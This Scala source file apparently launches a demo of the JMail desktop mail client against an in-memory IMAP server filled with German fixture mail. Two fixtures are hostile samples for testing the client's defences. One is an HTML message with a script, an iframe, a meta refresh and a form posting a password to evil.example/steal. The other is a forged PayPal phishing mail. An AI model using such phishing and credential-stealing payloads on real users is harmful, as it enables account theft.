package com.anjunar.jmail.app

import java.awt.{Color, GradientPaint, RenderingHints}
import java.awt.image.BufferedImage
import java.io.ByteArrayOutputStream
import java.nio.charset.StandardCharsets
import java.nio.file.{Files, Path}
import java.time.{ZoneId, ZonedDateTime}
import java.time.format.DateTimeFormatter
import java.util.{Base64, Locale}
import javax.imageio.ImageIO

import com.anjunar.jmail.core.DefaultAccounts
import com.anjunar.jmail.domain.Cancel
import com.anjunar.jmail.imap.ImapBackendFactory
import com.anjunar.jmail.platform.desktop.{DesktopAppFiles, DesktopLocations, DesktopLog, DesktopNotifier}
import com.anjunar.jmail.platform.jvm.{JcaCrypto, JvmCharsets, JvmTasks, SystemClock}
import com.anjunar.jmail.presentation.DefaultViewModels
import com.anjunar.jmail.sasl.{LoginMechanism, PlainMechanism, ScramSha256Mechanism}
import com.anjunar.jmail.spi.{Endpoint, SecretStore, TlsInfo, Timeouts, Transport, TransportConnector, TransportSecurity}
import com.anjunar.jmail.spi.testkit.{MemoryImapServer, MemorySecretStore}
import com.anjunar.jmail.state.{DefaultStateStore, JsonStateCodec}
import com.anjunar.jmail.ui.desktop.{FxAppThread, WindowFrame}
import com.anjunar.scalaee.cdi.testkit.CdiTestKit
import com.anjunar.scalaee.reflection.Reflection

/** The trial run of phase 1 without a mail server and without a real password: every bean of the application, the
  * browser host included, except the connector, which talks to an IMAP server in memory with a fixture mailbox, and
  * the secret store, which holds the fixture's password. The profile is a fresh folder unless one is given.
  *
  * `appDesktop/Test/runMain com.anjunar.jmail.app.DemoMain [--tour | --menus | --first | --arrive] [profile folder]`: with `--tour` the window goes
  * through [[DemoTour]], captures itself into `target/demo/` and closes; with `--menus` only through the menus on messages; with `--first` it only opens a message before the
  * browser host is up (use a profile folder twice: its list is there at once); with `--arrive` a message comes a few seconds
  * after the start, for the notification of the system.
  */
object DemoMain:
  def main(args: Array[String]): Unit =
    val tour    = args.contains("--tour")
    val profile = args.filterNot(_.startsWith("--")).headOption.map(Path.of(_)).getOrElse(Files.createTempDirectory("jmail-demo"))
    Files.createDirectories(profile)
    val first   = args.contains("--first")
    val menus   = args.contains("--menus")
    if tour || first || menus then
      val out = java.io.File("target/demo").getAbsoluteFile
      out.mkdirs()
      JMailApp.afterStart = Some(started => Thread.ofPlatform().name("demo-tour").start(() => {
        val script = DemoTour(started, out)
        if first then script.first() else script.run(onlyMenus = menus)
      }))
    System.setProperty(DesktopLocations.ProfileProperty, profile.toString)
    val config = profile.resolve("config.json")
    if !Files.exists(config) then Files.writeString(config, DemoMailbox.config, StandardCharsets.UTF_8)
    System.out.println(s"JMail demo, profile $profile")

    val server  = DemoMailbox.server()
    if args.contains("--arrive") then
      JMailApp.afterStart = Some(started => Thread.ofPlatform().daemon().name("demo-arrive").start { () =>
        Thread.sleep(10000)
        server.synchronized(DemoMailbox.arrive(server))
        javafx.application.Platform.runLater(() => started.workspace.fetching.fetch())
      })
    val secrets = MemorySecretStore()
    secrets.secrets("jmail/a1") = server.password
    // The beans of the application by name: default discovery would also find the test kit's own extension.
    WindowFrame.enable()
    JMailApp.launch(() =>
      val kit = CdiTestKit
        .of(
          Reflection.of[JsonStateCodec],
          Reflection.of[DefaultStateStore],
          Reflection.of[DefaultAccounts],
          Reflection.of[DefaultViewModels],
          Reflection.of[ImapBackendFactory],
          Reflection.of[PlainMechanism],
          Reflection.of[LoginMechanism],
          Reflection.of[ScramSha256Mechanism],
          Reflection.of[JvmCharsets],
          Reflection.of[JcaCrypto],
          Reflection.of[JvmTasks],
          Reflection.of[SystemClock],
          Reflection.of[DesktopAppFiles],
          Reflection.of[DesktopLog],
          Reflection.of[DesktopNotifier],
          Reflection.of[FxAppThread],
          Reflection.of[com.anjunar.jmail.store.SqliteMailStore])
        .mock[TransportConnector](Serialized(server))
        .mock[SecretStore](secrets)
        .start()
      Beans.from(kit.container, () => kit.close()))

  /** The memory server is single-threaded; every account session talks to it from its own worker. */
  private final class Serialized(server: MemoryImapServer) extends TransportConnector:
    def connect(endpoint: Endpoint, security: TransportSecurity, timeouts: Timeouts, cancel: Cancel): Transport =
      val inner = server.synchronized(server.connector.connect(endpoint, security, timeouts, cancel))
      new Transport:
        def read(buffer: Array[Byte], offset: Int, length: Int): Int = server.synchronized(inner.read(buffer, offset, length))
        def write(buffer: Array[Byte], offset: Int, length: Int): Unit = server.synchronized(inner.write(buffer, offset, length))
        def flush(): Unit                = server.synchronized(inner.flush())
        def startTls(): TlsInfo          = server.synchronized(inner.startTls())
        def tls: Option[TlsInfo]         = server.synchronized(inner.tls)
        def close(): Unit                = server.synchronized(inner.close())

/** The fixture mailbox of the trial run: what a mail client meets on a normal day. */
object DemoMailbox:
  val config: String =
    """{
      |  "version": 1,
      |  "accounts": [ { "id": "a1", "name": "Ada (Demo)", "protocol": "imap",
      |    "incoming": { "host": "imap.example.org", "port": 993, "security": "implicit" },
      |    "auth": { "kind": "password", "user": "ada", "secret": "jmail/a1" },
      |    "identities": [ { "name": "Ada", "address": "ada@example.org", "signature": "Ada" } ] } ]
      |}""".stripMargin

  private val zone      = ZoneId.of("Europe/Berlin")
  private val internal  = DateTimeFormatter.ofPattern("dd-MMM-yyyy HH:mm:ss Z", Locale.ENGLISH)
  private val header    = DateTimeFormatter.RFC_1123_DATE_TIME

  def server(): MemoryImapServer =
    val now    = ZonedDateTime.now(zone).withSecond(0).withNano(0)
    // Without IDLE: its read waits for the server, and the connections of this demo take turns on one lock.
    val server = MemoryImapServer(MemoryImapServer.Full - "IDLE")
    server.create("INBOX")
    server.create("Drafts", Some("\\Drafts"))
    server.create("Gesendet", Some("\\Sent"))
    server.create("Papierkorb", Some("\\Trash"))
    server.create("Archiv/2025")
    server.create("Archiv/2026")
    server.create("Vereine")

    def put(folder: String, minutesAgo: Long, seen: Boolean, bytes: ZonedDateTime => Array[Byte], thread: String = ""): Unit =
      val at = now.minusMinutes(minutesAgo)
      val _  = server.deliver(folder, bytes(at), if seen then Set("\\Seen") else Set.empty, at.format(internal), thread)

    // Older mail first: a page of a hundred and more, so the list loads the rest at its end.
    for i <- 1 to 140 do
      put("INBOX", 60L * 24 * (3 + i), seen = true, at =>
        plain(at, s"Verein ${1 + i % 7} <verein${1 + i % 7}@example.org>", s"Rundschreiben Nr. ${141 - i}",
          s"Liebe Mitglieder,\n\ndies ist Rundschreiben Nr. ${141 - i}.\n\nViele Grüße\nder Vorstand\n"))
    for i <- 1 to 12 do
      put("Archiv/2025", 60L * 24 * (300 + i), seen = true, at =>
        plain(at, "Bob <bob@example.org>", s"Projekt Phase $i", s"Abgeschlossen: Phase $i.\n"))
    put("Gesendet", 60L * 3, seen = true, at =>
      plain(at, "Ada <ada@example.org>", "Re: Termin am Freitag", "Freitag 10 Uhr passt mir gut.\n\nAda\n"))

    // A conversation long enough to be folded above its message.
    for i <- 1 to 22 do
      val sent = i % 2 == 0
      put(if sent then "Gesendet" else "INBOX", 60L * 24 + 60L * 5 * (22 - i), seen = true, talk(i, sent), thread = "Ttalk")

    put("Drafts", 30, seen = true, draft)

    put("INBOX", 60L * 26, seen = true, reportWithImage)
    put("INBOX", 60L * 5, seen = false, flowedReply)
    put("INBOX", 60L * 2, seen = false, newsletter)
    put("INBOX", 55, seen = false, forged)
    put("INBOX", 47, seen = false, scripted)
    put("INBOX", 12, seen = false, at =>
      plain(at, "Carla <carla@example.org>", "Termin am Freitag",
        "Hallo Ada,\n\npasst dir Freitag um 10 Uhr? Die Unterlagen liegen unter https://example.org/unterlagen bereit.\n\nCarla\n"))
    server

  /** A message that comes while JMail runs. */
  def arrive(server: MemoryImapServer): Unit =
    val at = ZonedDateTime.now(zone)
    val _  = server.deliver("INBOX", plain(at, "Carla <carla@example.org>", "Grüße aus Köln", "Hallo Ada,\n\nich bin gut angekommen.\n\nCarla\n"),
      Set.empty, at.format(internal))

  private def mail(lines: String*): Array[Byte] = lines.mkString("\r\n").getBytes(StandardCharsets.UTF_8)

  private var counter = 0
  private def heads(at: ZonedDateTime, from: String, subject: String): Seq[String] =
    counter += 1
    Seq(s"From: $from", "To: Ada <ada@example.org>", s"Subject: $subject", s"Message-ID: <demo$counter@example.org>",
      s"Date: ${at.format(header)}", "MIME-Version: 1.0")

  private def plain(at: ZonedDateTime, from: String, subject: String, text: String): Array[Byte] =
    mail((heads(at, from, encoded(subject)) ++ Seq("Content-Type: text/plain; charset=utf-8",
      "Content-Transfer-Encoding: base64", "") ++ base64Lines(text.getBytes(StandardCharsets.UTF_8)) :+ "")*)

  private def talk(i: Int, sent: Boolean)(at: ZonedDateTime): Array[Byte] =
    val (from, to) = if sent then ("Ada <ada@example.org>", "Support <support@example.net>") else ("Support <support@example.net>", "Ada <ada@example.org>")
    mail(Seq(s"From: $from", s"To: $to", "Subject: Anfrage zum Vertrag", s"Message-ID: <talk$i@example.org>",
      s"Date: ${at.format(header)}") ++ (if i > 1 then Seq("References: <talk1@example.org>", s"In-Reply-To: <talk${i - 1}@example.org>") else Nil) ++
      Seq("MIME-Version: 1.0", "Content-Type: text/plain; charset=utf-8", "", s"Nachricht $i der Unterhaltung.", "", "Hier steht der Text, um den es geht.", "")*)

  private def reportWithImage(at: ZonedDateTime): Array[Byte] =
    mail((heads(at, "Bob <bob@example.org>", "Quartalsbericht mit Grafik") ++ Seq(
      "Content-Type: multipart/mixed; boundary=\"mix\"", "",
      "--mix", "Content-Type: multipart/related; boundary=\"rel\"", "",
      "--rel", "Content-Type: multipart/alternative; boundary=\"alt\"", "",
      "--alt", "Content-Type: text/plain; charset=utf-8", "", "Hallo Ada, anbei der Bericht. Die Grafik zeigt den Verlauf.",
      "--alt", "Content-Type: text/html; charset=utf-8", "",
      "<div style=\"font-family:Segoe UI,sans-serif\"><h2 style=\"color:#2b5797\">Quartalsbericht</h2>",
      "<p>Hallo Ada,</p><p>anbei der Bericht. Die Grafik zeigt den Verlauf:</p>",
      "<p><img src=\"cid:grafik@example.org\" alt=\"Grafik\" width=\"320\" height=\"160\"></p>",
      "<table border=\"1\" cellpadding=\"6\" style=\"border-collapse:collapse\"><tr><th>Quartal</th><th>Wert</th></tr>",
      "<tr><td>Q1</td><td>12</td></tr><tr><td>Q2</td><td>17</td></tr><tr><td>Q3</td><td>23</td></tr></table>",
      "<p>Viele Grüße<br>Bob</p></div>",
      "--alt--",
      "--rel", "Content-Type: image/png", "Content-ID: <grafik@example.org>", "Content-Disposition: inline; filename=\"grafik.png\"",
      "Content-Transfer-Encoding: base64", "") ++ base64Lines(chart()) ++ Seq(
      "--rel--",
      "--mix", "Content-Type: application/pdf; name=\"Bericht.pdf\"", "Content-Disposition: attachment; filename=\"Bericht.pdf\"",
      "Content-Transfer-Encoding: base64", "") ++ base64Lines("%PDF-1.4\n%%EOF\n".getBytes(StandardCharsets.US_ASCII)) ++ Seq(
      "--mix--", ""))*)

  /** A draft of another mail program: formatted, with a quote, an embedded image and a file. */
  private def draft(at: ZonedDateTime): Array[Byte] =
    mail((heads(at, "Ada <ada@example.org>", "Re: Angebot").map(l => if l.startsWith("To:") then "To: Bob <bob@example.org>" else l) ++ Seq(
      "Content-Type: multipart/mixed; boundary=\"mix\"", "",
      "--mix", "Content-Type: multipart/related; boundary=\"rel\"", "",
      "--rel", "Content-Type: text/html; charset=utf-8", "",
      "<p>Hallo <b>Bob</b>,</p><p>das <span style=\"color:#1f3864\">Angebot</span> passt, bis auf zwei Punkte:</p>",
      "<ul><li>der Liefertermin</li><li>die <i>Wartung</i></li></ul>",
      "<p><img src=\"cid:grafik@example.org\" alt=\"Grafik\"></p>",
      "<p>Bob schrieb:</p><blockquote type=\"cite\"><p>Was hältst du vom Angebot?</p></blockquote>",
      "--rel", "Content-Type: image/png", "Content-ID: <grafik@example.org>", "Content-Disposition: inline",
      "Content-Transfer-Encoding: base64", "") ++ base64Lines(chart()) ++ Seq(
      "--rel--",
      "--mix", "Content-Type: application/pdf; name=\"Angebot.pdf\"", "Content-Disposition: attachment; filename=\"Angebot.pdf\"",
      "Content-Transfer-Encoding: base64", "") ++ base64Lines("%PDF-1.4\n%%EOF\n".getBytes(StandardCharsets.US_ASCII)) ++ Seq(
      "--mix--", ""))*)

  private def flowedReply(at: ZonedDateTime): Array[Byte] =
    mail((heads(at, "Carla <carla@example.org>", "Re: Wie geht's?") ++ Seq(
      "Content-Type: text/plain; charset=utf-8; format=flowed", "Content-Transfer-Encoding: 8bit", "",
      "> Wie geht's? Lange nichts gehört.", ">", "> Ada", "",
      "Gut, danke! Dieser Absatz ist im Format flowed geschrieben und ",
      "wird deshalb zu einer Zeile zusammengefügt, so breit wie das ",
      "Fenster.", "", "Grüße aus Köln", "Carla", ""))*)

  private def newsletter(at: ZonedDateTime): Array[Byte] =
    mail((heads(at, "Neuigkeiten <news@example.org>", "Neuigkeiten im Dezember") ++ Seq(
      "Content-Type: text/html; charset=utf-8", "",
      "<div style=\"font-family:Georgia,serif;max-width:560px\">",
      "<h1 style=\"color:#7a2e2e\">Neuigkeiten im Dezember</h1>",
      // .invalid never resolves (RFC 2606): released, the request goes out and finds nothing, no host is contacted
      "<p><img src=\"https://banner.invalid/dezember.png\" alt=\"[externes Banner]\" width=\"480\" height=\"60\"></p>",
      "<p>Dieser Brief lädt ein externes Bild. JMail blockiert es, bis du es erlaubst.</p>",
      "<p><a href=\"https://example.org/dezember\">Weiterlesen auf example.org</a></p>",
      "<img src=\"https://tracker.example/pixel.gif\" width=\"1\" height=\"1\">",
      "</div>", ""))*)

  private def scripted(at: ZonedDateTime): Array[Byte] =
    mail((heads(at, "Mallory <mallory@example.net>", "Bitte Konto bestätigen") ++ Seq(
      "Content-Type: text/html; charset=utf-8", "",
      "<p id=\"x\">Dieser Text bleibt stehen: ein Skript dieser Nachricht läuft nicht.</p>",
      "<script>document.getElementById('x').textContent = 'SKRIPT LIEF';</script>",
      "<form action=\"https://evil.example/steal\" method=\"post\"><input name=\"pw\" placeholder=\"Passwort\">",
      "<button type=\"submit\">Senden</button></form>",
      "<iframe src=\"https://evil.example/frame\" width=\"200\" height=\"40\"></iframe>",
      "<meta http-equiv=\"refresh\" content=\"0; url=https://evil.example/\">",
      "<p><a href=\"https://evil.example/login\">Hier bestätigen</a></p>", ""))*)

  /** A forged sender, with what the receiving server found out. */
  private def forged(at: ZonedDateTime): Array[Byte] =
    mail((Seq("Received: from unknown (198.51.100.7) by mx.example.org; " + at.format(header),
      "Authentication-Results: mx.example.org; spf=fail smtp.mailfrom=paypal.com; dkim=none; dmarc=fail (p=reject) header.from=paypal.com") ++
      heads(at, "\"PayPal Service\" <service@paypal.com>", "Ihr Konto wurde eingeschränkt") ++ Seq(
      "Reply-To: hilfe@konto-pruefung.example", "Content-Type: text/plain; charset=utf-8", "",
      "Guten Tag,", "", "bitte antworten Sie mit Ihren Zugangsdaten.", ""))*)

  /** A chart as PNG, drawn here so the fixture carries no binary. */
  private def chart(): Array[Byte] =
    val image = BufferedImage(320, 160, BufferedImage.TYPE_INT_RGB)
    val g     = image.createGraphics()
    g.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON)
    g.setPaint(GradientPaint(0, 0, Color(0xf3, 0xf6, 0xfb), 0, 160, Color.WHITE))
    g.fillRect(0, 0, 320, 160)
    val values = Seq(12, 17, 23, 19, 28)
    values.zipWithIndex.foreach { (v, i) =>
      g.setColor(Color(0x2b, 0x57, 0x97))
      g.fillRect(30 + i * 56, 150 - v * 4, 36, v * 4)
    }
    g.dispose()
    val out = ByteArrayOutputStream()
    ImageIO.write(image, "png", out)
    out.toByteArray

  private def base64Lines(bytes: Array[Byte]): Seq[String] =
    Base64.getEncoder.encodeToString(bytes).grouped(76).toSeq

  /** RFC 2047 for a subject outside ASCII. */
  private def encoded(text: String): String =
    if text.forall(_ < 128) then text
    else "=?utf-8?B?" + Base64.getEncoder.encodeToString(text.getBytes(StandardCharsets.UTF_8)) + "?="
